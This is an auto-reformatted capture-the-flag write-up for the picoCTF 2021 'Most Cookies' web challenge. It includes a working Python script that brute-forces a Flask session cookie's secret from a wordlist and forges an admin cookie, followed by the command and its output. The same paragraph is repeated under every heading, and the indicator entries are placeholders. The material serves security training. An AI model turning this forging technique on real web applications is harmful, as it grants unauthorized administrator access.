# Most Cookies

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FB23DBBAEA87728C`
> Repository: xnomas/PicoCTF-2021-Writeups
> Original path: Most_Cookies/README.md
> Source: https://github.com/xnomas/PicoCTF-2021-Writeups/blob/efe24043674b05bc524142d193a3d70ab2c4f148/Most_Cookies/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

We received the server source code. The most important part for us is the server list of secret keys: The source code used there is exactly what is needed to solve this challenge. And unlike the author (Luke Paris, great job) we don't have to scrape for the secret keys:

## Concept

We received the server source code. The most important part for us is the server list of secret keys: The source code used there is exactly what is needed to solve this challenge. And unlike the author (Luke Paris, great job) we don't have to scrape for the secret keys:

## Objective

Reproduce the documented solution for Most Cookies and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- The how to
- The how to (command 2)
- The how to (command 3)

## Tools

python

## Phases

### analysis: The how to

We received the server source code. The most important part for us is the server list of secret keys: The source code used there is exactly what is needed to solve this challenge. And unlike the author (Luke Paris, great job) we don't have to scrape for the secret keys:

```py
cookie_names = ["snickerdoodle", "chocolate chip", "oatmeal raisin", "gingersnap", 
"shortbread", "peanut butter", "whoopie pie", "sugar", "molasses", "kiss", 
"biscotti", "butter", "spritz", "snowball", "drop", "thumbprint", "pinwheel", 
"wafer", "macaroon", "fortune", "crinkle", "icebox", "gingerbread", "tassie", 
"lebkuchen", "macaron", "black and white", "white chocolate macadamia"]
```

### analysis: The how to (command 2)

We received the server source code. The most important part for us is the server list of secret keys: The source code used there is exactly what is needed to solve this challenge. And unlike the author (Luke Paris, great job) we don't have to scrape for the secret keys:

```py
import flask
import hashlib

from sys import argv
from flask.json.tag import TaggedJSONSerializer
from itsdangerous import URLSafeTimedSerializer, TimestampSigner, BadSignature

cookie = argv[1]

cookie_names = ["snickerdoodle", "chocolate chip", "oatmeal raisin", "gingersnap", 
"shortbread", "peanut butter", "whoopie pie", "sugar", "molasses", "kiss", 
"biscotti", "butter", "spritz", "snowball", "drop", "thumbprint", "pinwheel", 
"wafer", "macaroon", "fortune", "crinkle", "icebox", "gingerbread", "tassie", 
"lebkuchen", "macaron", "black and white", "white chocolate macadamia"]

real_secret = ''

for secret in cookie_names:
	try:
		serializer = URLSafeTimedSerializer(
   			secret_key=secret,	
   			salt='cookie-session',
   			serializer=TaggedJSONSerializer(),
   			signer=TimestampSigner,
   			signer_kwargs={
   				'key_derivation' : 'hmac',
   				'digest_method' : hashlib.sha1
   		}).loads(cookie)
	except BadSignature:
		continue

	print(f'Secret key: {secret}')
	real_secret = secret

session = {'very_auth' : 'admin'}

print(URLSafeTimedSerializer(
	secret_key=real_secret,
	salt='cookie-session',
	serializer=TaggedJSONSerializer(),
	signer=TimestampSigner,
	signer_kwargs={
		'key_derivation' : 'hmac',
		'digest_method' : hashlib.sha1
	}
).dumps(session))
```

### analysis: The how to (command 3)

We received the server source code. The most important part for us is the server list of secret keys: The source code used there is exactly what is needed to solve this challenge. And unlike the author (Luke Paris, great job) we don't have to scrape for the secret keys:

```bash
python3 solve.py eyJ2ZXJ5X2F1dGgiOiJibGFuayJ9.YGDN9Q.OQfLsrc3CI1o1FnNcfKIritiSiU
Secret key: chocolate chip
eyJ2ZXJ5X2F1dGgiOiJhZG1pbiJ9.YGDOnQ.7XmRCoG9kNKi2lcgJ11-PXB2SBo
```

## Source

- Repository: `xnomas/PicoCTF-2021-Writeups`
- Path: `Most_Cookies/README.md`
- Commit: `efe24043674b05bc524142d193a3d70ab2c4f148`
- URL: https://github.com/xnomas/PicoCTF-2021-Writeups/blob/efe24043674b05bc524142d193a3d70ab2c4f148/Most_Cookies/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
